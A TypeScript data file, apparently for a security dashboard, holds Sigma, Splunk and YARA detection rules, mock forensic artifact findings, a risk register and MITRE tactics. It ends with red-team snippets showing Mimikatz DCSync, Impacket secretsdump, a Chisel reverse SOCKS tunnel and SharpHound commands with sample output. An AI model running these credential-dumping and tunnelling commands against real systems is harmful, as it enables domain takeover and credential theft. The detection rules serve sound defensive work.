export interface DetectionRule {
  id: 'pth' | 'cs' | 'lolbins';
  label: string;
  icon: string;
  file: string;
  mitre: string;
  severity: 'CRITICAL' | 'HIGH';
  sigma: string;
  splunk: string;
  yara: string;
}

export const DETECTION_RULES: Record<'pth' | 'cs' | 'lolbins', DetectionRule> = {
  pth: {
    id: 'pth',
    label: 'Pass-the-Hash (Event 4624)',
    icon: 'key',
    file: 'win_security_pass_the_hash_logon.yml',
    mitre: 'T1550.002',
    severity: 'CRITICAL',
    sigma: `title: Potential Pass the Hash Logon Activity
id: 54a7cbb0-2e06-4b44-a859-99450a8b9ef5
status: production
description: Detects logon events with LogonType 9 (NewCredentials) combined with NTLM authentication package and non-local network address.
references:
  - https://attack.mitre.org/techniques/T1550/002/
author: Kataksh Threat Detection Ops
date: 2025/03/12
tags:
  - attack.lateral_movement
  - attack.t1550.002
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: 9
    LogonProcessName: 'seclogo'
    AuthenticationPackageName: 'Negotiate'
  filter:
    TargetUserName|endswith: '$'
  condition: selection and not filter
falsepositives:
  - Legitimate runas /netonly commands run by administrators
level: high`,
    splunk: `index=wineventlog EventCode=4624 Logon_Type=9 Authentication_Package=Negotiate Logon_Process=seclogo
| search NOT Target_User_Name="*$"
| stats count min(_time) as firstTime max(_time) as lastTime by src_ip, Target_User_Name, ComputerName
| eval message="Potential Pass-the-Hash (Type 9 Logon) on ".ComputerName
| where count > 0`,
    yara: `rule Cobalt_PassTheHash_Artefact {
    meta:
        description = "Identifies in-memory Pass-the-Hash helper payload execution"
        author = "Kataksh SOC"
        mitre_att = "T1550.002"
    strings:
        $s1 = "seclogo" ascii wide
        $s2 = "LsaLogonUser" ascii
        $hex1 = { 89 45 FC 8B 45 FC 83 F8 09 75 }
    condition:
        all of ($s*) and $hex1
}`,
  },
  cs: {
    id: 'cs',
    label: 'Cobalt Strike Beaconing',
    icon: 'wifi_tethering',
    file: 'net_c2_cobaltstrike_beacon_jitter.yml',
    mitre: 'T1071.001',
    severity: 'HIGH',
    sigma: `title: Cobalt Strike Default Malleable C2 Beaconing Pattern
id: 9a2f6470-388e-4a69-a1b9-389eef345bc7
status: production
description: Detects outbound HTTP requests with persistent sleep-jitter timing matching default Cobalt Strike malleable profiles.
references:
  - https://attack.mitre.org/techniques/T1071/001/
tags:
  - attack.command_and_control
  - attack.t1071.001
logsource:
  category: proxy
detection:
  selection:
    c-uri|contains:
      - '/match'
      - '/submit.php?id='
      - '/__utm.gif'
    cs-method: 'GET'
    cs(User-Agent)|startswith: 'Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1;'
  condition: selection
level: high`,
    splunk: `index=proxy (cs_method="GET" OR cs_method="POST")
| eval uri_path=lower(cs_uri_path)
| search uri_path IN ("/match", "/submit.php*", "/__utm.gif")
| stats count, distinct_count(cs_uri_path) as unique_paths, var(duration) as jitter_var by src_ip, dst_ip
| where count > 20 AND jitter_var < 5
| eval alert="Potential C2 Beaconing Lock"`,
    yara: `rule CobaltStrike_Malleable_Buffer {
    meta:
        description = "Detects unpacked Cobalt Strike beacon stager in memory"
        author = "Kataksh Research"
        mitre_att = "T1071.001"
    strings:
        $beacon_sleep = { 68 ?? ?? ?? ?? E8 ?? ?? ?? ?? 85 C0 74 12 }
        $c2_header = "Accept: text/html,application/xhtml+xml,application/xml" ascii
        $cs_guid = "%08x%08x%08x%08x" ascii
    condition:
        2 of them
}`,
  },
  lolbins: {
    id: 'lolbins',
    label: 'LOLBins (Certutil Download)',
    icon: 'terminal',
    file: 'win_process_lolbins_certutil_download.yml',
    mitre: 'T1105',
    severity: 'CRITICAL',
    sigma: `title: Suspicious File Ingress via CertUtil LOLBin
id: 3c26a090-671e-4503-bc97-e83713028d6c
status: production
description: Detects execution of CertUtil.exe with parameters used to fetch remote payloads, bypassing basic download policies.
tags:
  - attack.defense_evasion
  - attack.t1105
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains:
      - 'urlcache'
      - 'verifyctl'
      - '-split'
      - '-f'
  condition: selection
level: critical`,
    splunk: `index=wineventlog EventCode=4688 Image="*\\\\certutil.exe"
| search CommandLine="*urlcache*" OR CommandLine="*-split*" OR CommandLine="*verifyctl*"
| table _time, NewProcessName, CommandLine, ParentProcessName, User, ComputerName`,
    yara: `rule LOLBIN_CertUtil_ScriptBlock {
    meta:
        description = "Flags certutil download payload staging inside PowerShell Event 4104"
        author = "Kataksh Blue"
        mitre_att = "T1105"
    strings:
        $c1 = "certutil" nocase ascii wide
        $p1 = "-urlcache" nocase ascii wide
        $p2 = "-split" nocase ascii wide
        $p3 = "http" nocase ascii wide
    condition:
        $c1 and ($p1 or $p2) and $p3
}`,
  },
};

export interface ForensicArtifact {
  id: 'prefetch' | 'lnk' | 'shellbags' | 'srum' | 'usn';
  label: string;
  tag: string;
  desc: string;
  status: string;
  command: string;
  jsonFields: { key: string; value: string; color?: string }[];
}

export const FORENSIC_ARTIFACTS: Record<'prefetch' | 'lnk' | 'shellbags' | 'srum' | 'usn', ForensicArtifact> = {
  prefetch: {
    id: 'prefetch',
    label: 'Prefetch Files (.pf)',
    tag: 'EXEC ARTIFACT',
    desc: 'C:\\Windows\\Prefetch execution proof and run counts.',
    status: 'PARSING_COMPLETE [0.003s]',
    command: 'artifact_extractor.py --target C:\\Windows\\Prefetch\\MIMIKATZ.EXE-84E3AB21.pf --format=json',
    jsonFields: [
      { key: 'executable_name', value: '"MIMIKATZ.EXE"', color: 'text-tertiary-fixed' },
      { key: 'hash_variant', value: '"0x84E3AB21"', color: 'text-tertiary-fixed' },
      { key: 'run_count', value: '14', color: 'text-secondary-fixed' },
      { key: 'last_run_time_utc', value: '"2025-02-18 03:42:19.492014"', color: 'text-primary' },
      { key: 'previous_run_times', value: '["2025-02-18 03:20:11.103991", "2025-02-17 21:04:12.871230"]', color: 'text-on-surface-variant' },
      {
        key: 'loaded_dll_artifacts',
        value: '["NTDLL.DLL", "SECUR32.DLL", "\\\\TEMP\\\\SVCHOST_INJECT.DLL"]',
        color: 'text-tertiary-fixed',
      },
      { key: 'forensic_finding', value: '"CONFIRMED_CREDENTIAL_DUMPING_EXECUTION"', color: 'text-error font-bold' },
    ],
  },
  lnk: {
    id: 'lnk',
    label: 'LNK Shortcuts & Jump Lists',
    tag: 'FILE ACCESS',
    desc: 'Target MAC timestamps, volume serials, file sizes.',
    status: 'PARSING_COMPLETE [0.005s]',
    command: 'lnk_parser.exe --file "C:\\Users\\admin\\Recent\\Confidential_Exfil.docx.lnk"',
    jsonFields: [
      { key: 'target_relative_path', value: '"..\\\\..\\\\AppData\\\\Local\\\\Temp\\\\Confidential_Exfil.docx"', color: 'text-tertiary-fixed' },
      { key: 'target_file_size_bytes', value: '849201', color: 'text-secondary-fixed' },
      { key: 'drive_type', value: '"DRIVE_REMOVABLE (USB Thumbdrive)"', color: 'text-primary' },
      { key: 'volume_serial_number', value: '"0x4C3A-99F1"', color: 'text-primary-container' },
      { key: 'target_created_timestamp', value: '"2025-02-18 01:15:02.000 UTC"', color: 'text-outline' },
      { key: 'target_modified_timestamp', value: '"2025-02-18 03:39:10.000 UTC"', color: 'text-outline' },
      { key: 'local_machine_mac_id', value: '"00:1A:2B:3C:4D:5E"', color: 'text-tertiary-fixed' },
      { key: 'forensic_finding', value: '"PROVEN_FILE_OPENING_VIA_EXTERNAL_STORAGE"', color: 'text-secondary-container font-bold' },
    ],
  },
  shellbags: {
    id: 'shellbags',
    label: 'Shellbags Registry Keys',
    tag: 'FOLDER BROWSING',
    desc: 'Proof of deleted folder traversal in Explorer.',
    status: 'PARSING_COMPLETE [0.004s]',
    command: 'shellbags_viewer.py --hive UsrClass.dat --user "svc_deploy"',
    jsonFields: [
      { key: 'bagpath', value: '"Local Settings\\\\Software\\\\Microsoft\\\\Windows\\\\Shell\\\\Bags\\\\182\\\\Shell"', color: 'text-tertiary-fixed' },
      { key: 'folder_name', value: '"\\\\\\\\192.168.1.150\\\\c$\\\\Finance_Backups"', color: 'text-primary' },
      { key: 'folder_type', value: '"Network Shared Storage"', color: 'text-outline' },
      { key: 'first_browsed_time', value: '"2025-02-18 02:45:11 UTC"', color: 'text-secondary-fixed' },
      { key: 'last_browsed_time', value: '"2025-02-18 03:30:45 UTC"', color: 'text-secondary-fixed' },
      { key: 'folder_currently_exists_on_disk', value: 'false', color: 'text-error font-bold' },
      { key: 'forensic_finding', value: '"RECON_OF_DELETED_OR_UNMOUNTED_DIRECTORY_CONFIRMED"', color: 'text-tertiary-fixed font-bold' },
    ],
  },
  srum: {
    id: 'srum',
    label: 'SRUM Database',
    tag: 'SYSTEM USAGE',
    desc: 'Network bytes exfiltrated by application over 30-days.',
    status: 'PARSING_COMPLETE [0.007s]',
    command: 'srum_dump.exe --database C:\\Windows\\System32\\sru\\SRUDB.dat',
    jsonFields: [
      { key: 'app_identifier', value: '"C:\\\\Users\\\\Public\\\\mega_uploader.exe"', color: 'text-error' },
      { key: 'user_sid', value: '"S-1-5-21-39281-1001"', color: 'text-primary' },
      { key: 'bytes_sent_outbound', value: '"18,492,108,800 (18.49 GB)"', color: 'text-error font-bold' },
      { key: 'bytes_received', value: '"1,048,576 (1 MB)"', color: 'text-secondary-fixed' },
      { key: 'interface_type', value: '"ETHERNET (Realtek Gaming GbE)"', color: 'text-outline' },
      { key: 'timestamp_window_utc', value: '"2025-02-18 03:00:00 - 04:00:00"', color: 'text-tertiary-fixed' },
      { key: 'forensic_finding', value: '"MASSIVE_UNAUTHORIZED_DATA_EXFILTRATION_VERIFIED"', color: 'text-error font-bold' },
    ],
  },
  usn: {
    id: 'usn',
    label: 'USN Change Journal ($J)',
    tag: 'FS TRANSACTION',
    desc: 'Record of every file creation, rename, and deletion.',
    status: 'PARSING_COMPLETE [0.002s]',
    command: 'usn_journal_parser.py -f "C:\\$Extend\\$UsnJrnl:$J"',
    jsonFields: [
      { key: 'usn_record_offset', value: '"0x000000049FA10"', color: 'text-outline' },
      { key: 'file_name', value: '"Company_Customer_DB.bak.enc"', color: 'text-primary' },
      { key: 'reason_flags', value: '["USN_REASON_FILE_CREATE", "USN_REASON_DATA_EXTEND", "USN_REASON_FILE_DELETE"]', color: 'text-primary-container' },
      { key: 'timestamp_utc', value: '"2025-02-18 03:41:09.119 UTC"', color: 'text-secondary-fixed' },
      { key: 'mft_reference_id', value: '"19284-3"', color: 'text-tertiary-fixed' },
      { key: 'forensic_finding', value: '"RANSOMWARE_ENCRYPTION_AND_ORIGINAL_FILE_DELETION"', color: 'text-error font-bold' },
    ],
  },
};

export interface RiskEntry {
  key: 'R1' | 'R2' | 'R3';
  badge: string;
  severity: string;
  title: string;
  desc: string;
  inherent: string;
  residual: string;
  efficacy: string;
  controls: string[];
}

export const RISK_DATABASE: Record<'R1' | 'R2' | 'R3', RiskEntry> = {
  R1: {
    key: 'R1',
    badge: '[REG-ENTRY: #R1]',
    severity: 'CRITICAL EXPOSURE',
    title: 'Ransomware Data Exfiltration via Phishing Vector',
    desc: 'Adversary executes multi-stage macro execution leading to dual-extortion scheme with active Active Directory lateral propagation.',
    inherent: '$3.8M USD (P90)',
    residual: '$120K USD (P90)',
    efficacy: '96.8% Reduction',
    controls: [
      'Hardware FIDO2 WebAuthn MFA Enforced',
      'EDR Agent Ring-Fencing & Host Isolation',
      'Immutable WORM S3 Backups with Daily Drill',
    ],
  },
  R2: {
    key: 'R2',
    badge: '[REG-ENTRY: #R2]',
    severity: 'HIGH RESIDUAL RISK',
    title: 'Public Cloud Bucket Drift & IAM Privilege Creep',
    desc: 'Misconfigured Terraform state allowing unintended Read permissions on object storage containing sanitized staging telemetry.',
    inherent: '$1.4M USD (P90)',
    residual: '$42K USD (P90)',
    efficacy: '97.0% Reduction',
    controls: [
      'AWS SCP Enforcing S3 Block Public Access',
      'Continuous Cloud Custodian Policy Guardrails',
      'Automated PR Linter via Checkov in CI/CD',
    ],
  },
  R3: {
    key: 'R3',
    badge: '[REG-ENTRY: #R3]',
    severity: 'ELEVATED VECTOR',
    title: 'Hardcoded API Token Leaked in Public Fork',
    desc: 'Developer mistakenly checks temporary testing Bearer token into a public repository mirror during fast deployment cycle.',
    inherent: '$950K USD (P90)',
    residual: '$18K USD (P90)',
    efficacy: '98.1% Reduction',
    controls: [
      'Pre-commit Git-Secrets Hook Pre-Push',
      'Vault Dynamic Secrets with 60-Minute TTL',
      'GitHub Push Protection & Token Auto-Revocation',
    ],
  },
};

export const MITRE_TACTICS = [
  { name: 'Recon', code: 'TA0043', highlight: false, techniques: ['T1595 Active Scanning', 'T1592 Gather Host Info', 'T1589 Gather Ident'] },
  { name: 'Resource Dev', code: 'TA0042', highlight: false, techniques: ['T1583 Acquire Infra', 'T1587 Develop Cap', 'T1588 Obtain Cap'] },
  { name: 'Init Access', code: 'TA0001', highlight: 'error' as const, techniques: ['T1566 Spearphish', 'T1190 Exploit Public', 'T1078 Valid Accounts'] },
  { name: 'Execution', code: 'TA0002', highlight: false, techniques: ['T1059 Command Int', 'T1204 User Exec', 'T1047 WMI Exec'] },
  { name: 'Persistence', code: 'TA0003', highlight: false, techniques: ['T1547 Boot Startup', 'T1543 Create Service', 'T1053 Sched Task'] },
  { name: 'Priv Esc', code: 'TA0004', highlight: 'error' as const, techniques: ['T1068 Exploit Priv', 'T1548 Abuse Elev', 'T1134 Token Manip'] },
  { name: 'Evasion', code: 'TA0005', highlight: false, techniques: ['T1562 Impair Def', 'T1055 Proc Inject', 'T1027 Obfuscated'] },
  { name: 'Cred Access', code: 'TA0006', highlight: 'emerald' as const, techniques: ['T1003 OS Dump', 'T1558 Steal Ticket', 'T1555 Cred Vault'] },
  { name: 'Discovery', code: 'TA0007', highlight: false, techniques: ['T1087 Account Disc', 'T1069 Group Disc', 'T1018 Remote Sys'] },
  { name: 'Lateral Move', code: 'TA0008', highlight: false, techniques: ['T1021 Remote Serv', 'T1550 Use Alt Auth', 'T1570 Lat Transfer'] },
  { name: 'Exfiltration', code: 'TA0010', highlight: false, techniques: ['T1041 Exfil Over C2', 'T1048 Alt Protocol', 'T1567 Exfil Cloud'] },
];

export const RED_TEAM_SNIPPETS = [
  {
    id: 'mimikatz',
    title: 'MIMIKATZ // DCSYNC KRBTGT HASH HARVEST',
    dotColor: 'bg-error',
    titleColor: 'text-error',
    code: 'privilege::debug\nlsadump::dcsync /domain:corp.internal /user:krbtgt',
    output: 'User : krbtgt [502] | Hash NTLM: 9e32a02b781fbc9c09930fecf31cfa7d -> Golden Ticket Generation Available.',
  },
  {
    id: 'impacket',
    title: 'IMPACKET // REMOTE SAM & LSA EXTRACTION',
    dotColor: 'bg-primary-container',
    titleColor: 'text-primary',
    code: "secretsdump.py corp.internal/da_admin:'Pass123'@10.10.10.150 -just-dc-ntlm",
    output: '[*] Dumping Domain Credentials (DRSUAPI) | Administrator:500:aad3b4...:31d6cf...:::',
  },
  {
    id: 'chisel',
    title: 'CHISEL // REVERSE SOCKS5 TUNNEL THROUGH EGRESS',
    dotColor: 'bg-secondary-fixed',
    titleColor: 'text-secondary-fixed',
    code: './chisel client 192.168.45.20:8000 R:socks &',
    output: 'Connected to 192.168.45.20:8000 (socks5). Pivot established via proxychains 127.0.0.1:1080.',
  },
  {
    id: 'sharphound',
    title: 'SHARPHOUND // STEALTH MEMORY INGESTION',
    dotColor: 'bg-tertiary-fixed',
    titleColor: 'text-tertiary-fixed',
    code: 'Invoke-BloodHound -CollectionMethod All -ExcludeDCs -OutputDirectory C:\\Windows\\Temp',
    output: 'Status: Collected 1,204 objects, 42 Domain Admins, 18 ACL shortpaths. Archive: 20250228_BloodHound.zip.',
  },
];
